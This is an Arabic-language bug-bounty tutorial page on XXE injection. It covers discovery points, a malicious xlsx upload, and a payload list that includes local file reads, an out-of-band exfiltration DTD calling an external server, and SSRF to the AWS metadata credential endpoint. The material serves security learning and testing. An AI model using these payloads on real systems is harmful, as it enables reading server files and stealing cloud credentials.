> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/05-xxe-injection/README|📁 05-xxe-injection]]

---

# 💉 ثغرة حقن الكيانات الخارجية (XML External Entity - XXE Injection)

> **المرحلة**: 07.5 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $12,000 | **CVSS**: 9.1

---

## 1. ما هي الثغرة؟ (Bug Definition & Concept)
تحدث ثغرة **XXE** عندما يقوم خادم الويب بمعالجة مدخلات بصيغة **XML** تحتوي على مرجع إلى كيان خارجي (External Entity) باستخدام معالج XML قديم أو غير مهيأ أمنياً (مفعل فيه `External Entities`).
- **سبب الحدوث برمجياً**: افتراضياً، تسمح معالجات XML بتحميل ملفات من النظام المحلي عبر المعرف `SYSTEM "file:///..."` أو عبر الشبكة `SYSTEM "http://..."`.
- **الأثر الحقيقي (Impact)**:
  1. قراءة الملفات الحساسة من نظام السيرفر (`/etc/passwd`, `c:\windows\win.ini`, ملفات الـ Source Code والـ `.env`).
  2. تنفيذ هجمات SSRF واستهداف خدمات السحابة والشبكة الداخلية.
  3. حجب الخدمة (Billion Laughs Attack / XML Entity Expansion DoS).

---

## 2. الاستطلاع وتحديد الأماكن المعرضة للثغرة (Recon & Discovery)
أين تبحث عن ثغرة XXE أثناء الصيد؟

### أ) نقاط النهاية التي تستقبل XML صراحة:
- أي طلب HTTP يحتوي على ترويسة:
  `Content-Type: application/xml` أو `Content-Type: text/xml`.
- خدمات **SOAP Web Services** القديمة (`/ws`, `/soap`, `.asmx`, `.wsdl`).
- نقاط مصادقة **SAML SSO** (حيث يتم نقل التوكن المشفر كـ XML Assertion مشفر بـ base64).

### ب) تحويل طلبات JSON إلى XML (Content-Type Switching):
في كثير من الأحيان، يقبل السيرفر JSON افتراضياً، ولكنه يدعم XML إذا غيرت الترويسة!
- خذ طلب `POST /api/user` يرسل JSON:
```json
{"username": "admin", "email": "admin@test.com"}
```
- حول الترويسة إلى: `Content-Type: application/xml`.
- حول الـ Body إلى:
```xml
<user><username>admin</username><email>admin@test.com</email></user>
```
إذا قبل السيرفر الطلب وأجاب بـ `200 OK`، فالنقطة تقبل معالجة XML وجاهزة فوراً لفحص XXE!

### ج) فحص الملفات المرفوعة التي تحتوي على XML داخلياً:
1. **ملفات مايكروسوفت أوفيس الحديثة (`.xlsx`, `.docx`, `.pptx`)**: هي في الحقيقة ملفات مضغوطة (ZIP) تحتوي بداخلها على ملفات XML متعددة!
2. **ملفات الصور المتجهة (`.svg`)**: كود SVG هو كود XML خالص.
3. **ملفات الخرائط الصوتية وتنسيقات التصميم (`.gpx`, `.kml`, `.pdf`)**.

---

## 3. كيفية الاكتشاف والاستغلال خطوة بخطوة (Detection & Exploitation Flow)

### السيناريو 1: قراءة الملفات المحلية المباشرة (In-Band File Retrieval)
1. اعترض الطلب الذي يرسل بيانات XML في Burp Repeater.
2. أضف تعريف الـ `DOCTYPE` مع كيان خارجي يشير لملف النظام:
```http
POST /api/process-xml HTTP/1.1
Host: target.com
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```
3. أرسل الطلب، إذا عاد السيرفر بمحتويات ملف `/etc/passwd` داخل الاستجابة، فلديك ثغرة حرجة (Critical Bounty)!

---

### السيناريو 2: استغلال الـ Blind XXE وسحب البيانات خارج النطاق (OOB Exfiltration)
إذا كان السيرفر يعالج الـ XML لكنه لا يعرض أي نصوص في الرد (Blind):
1. افتح **Burp Collaborator** واحصل على نطاق اختبار `xyz.oastify.com`.
2. استضف ملف DTD خبيث على سيرفرك الخارجي (`evil.dtd`):
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://xyz.oastify.com/?data=%file;'>">
%eval;
%exfiltrate;
```
3. أرسل الطلب إلى الهدف ليستدعي ملف الـ DTD الخارجي:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY % dtd SYSTEM "http://your-server.com/evil.dtd"> %dtd; ]>
<data>test</data>
```
4. راقب Burp Collaborator: ستستلم طلباً يحتوي على محتوى ملف السيرفر الداخلي مشفراً في الرابط!

---

### السيناريو 3: ثغرة XXE عبر رفع ملفات إكسل (Excel .xlsx XXE)
1. أنشئ ملف إكسل فارغ `test.xlsx`.
2. فك ضغط الملف: `unzip test.xlsx -d excel_folder`.
3. افتح الملف `excel_folder/xl/workbook.xml` وأضف حمولة الـ XXE في أول سطر.
4. أعد ضغط المجلد: `zip -r xxe_exploit.xlsx ./*`.
5. ارفع الملف إلى الموقع في أي خانة "استيراد ملف إكسل / Import Customers".
6. عند معالجة الملف، يتم سحب الملفات أو تفعيل الـ SSRF فوراً!

---

## 4. ترسانة الحمولات وطرق التجاوز (Payloads & Bypasses)

### حمولات قراءة الملفات:
```xml
<!-- Linux -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">
<!ENTITY xxe SYSTEM "file:///etc/hosts">
<!ENTITY xxe SYSTEM "file:///proc/self/environ">

<!-- Windows -->
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
<!ENTITY xxe SYSTEM "file:///c:/boot.ini">

<!-- PHP Wrapper (لقراءة ملفات الـ Source Code مشفرة بـ base64 لتفادي انهيار المحلل) -->
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=config.php">
```

### حمولة SSRF عبر XXE إلى ميتاداتا السحابة (AWS):
```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<user><name>&xxe;</name></user>
```
